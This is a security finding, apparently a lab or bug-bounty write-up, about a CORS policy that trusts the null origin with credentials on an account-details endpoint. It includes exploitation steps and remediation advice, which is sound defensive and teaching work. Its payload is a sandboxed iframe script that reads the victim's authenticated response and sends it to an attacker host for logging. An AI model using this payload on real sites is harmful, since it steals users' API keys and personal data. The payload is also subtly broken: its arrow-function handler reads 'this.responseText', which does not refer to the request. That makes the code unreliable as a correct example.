# CORS Misconfiguration — Trusted Null Origin

**Severity:** 🟠 High
**Vulnerability Class:** Cross-Origin Resource Sharing (CORS) Misconfiguration (CWE-942)
**Target Endpoint:** `GET /accountDetails` (`Access-Control-Allow-Origin` / `Access-Control-Allow-Credentials`)

## Description

The application's CORS policy reflects and trusts requests carrying an `Origin: null` header, while also setting `Access-Control-Allow-Credentials: true`. Because a sandboxed iframe (without the `allow-same-origin` flag) automatically sends requests with a null origin, an attacker hosting malicious content anywhere on the web can trigger authenticated cross-origin requests and read back sensitive response data such as API keys, bypassing the same-origin policy entirely.

## Proof of Concept — Steps

1. Authenticate to the application and identify a sensitive endpoint (`accountDetails`) that returns an AJAX response containing an `Access-Control-Allow-Credentials: true` header.
2. Resend the request in an interception proxy with a manually added `Origin: null` header and observe that the server reflects `Access-Control-Allow-Origin: null` in its response.
3. Build an exploit page containing a sandboxed `<iframe sandbox="allow-scripts allow-top-navigation allow-forms">` (deliberately omitting `allow-same-origin`) whose inline script issues a credentialed `XMLHttpRequest` to the vulnerable endpoint.
4. Have the script forward the stolen response body to an attacker-controlled logging endpoint.
5. Confirm that visiting the exploit page while authenticated exfiltrates the victim's private account data (including any embedded API key) to the attacker.

## Payload / Evidence

```html
<iframe sandbox="allow-scripts allow-top-navigation allow-forms"
  srcdoc="<script>
    var req = new XMLHttpRequest();
    req.onload = () => location='https://attacker.example/log?key='+encodeURIComponent(this.responseText);
    req.open('get','https://[TARGET]/accountDetails',true);
    req.withCredentials = true;
    req.send();
  </script>"></iframe>
```

## Impact

Any origin — including a sandboxed, attacker-controlled iframe with no relationship to the target — can read authenticated, credentialed responses, leading to theft of API keys, personal data, or session-bound secrets at scale.

## Remediation Recommendations

- Never include `null` in an `Access-Control-Allow-Origin` allow-list; it is trivially spoofable via sandboxed iframes or local files.
- Maintain an explicit, server-side allow-list of trusted, fully-qualified HTTPS origins rather than reflecting the `Origin` header.
- Avoid combining `Access-Control-Allow-Credentials: true` with any dynamically reflected origin.
- Apply `SameSite` cookie attributes as a defense-in-depth control against cross-origin credential leakage.

---
*Reference class: OWASP Top 10 — A05:2021 Security Misconfiguration*
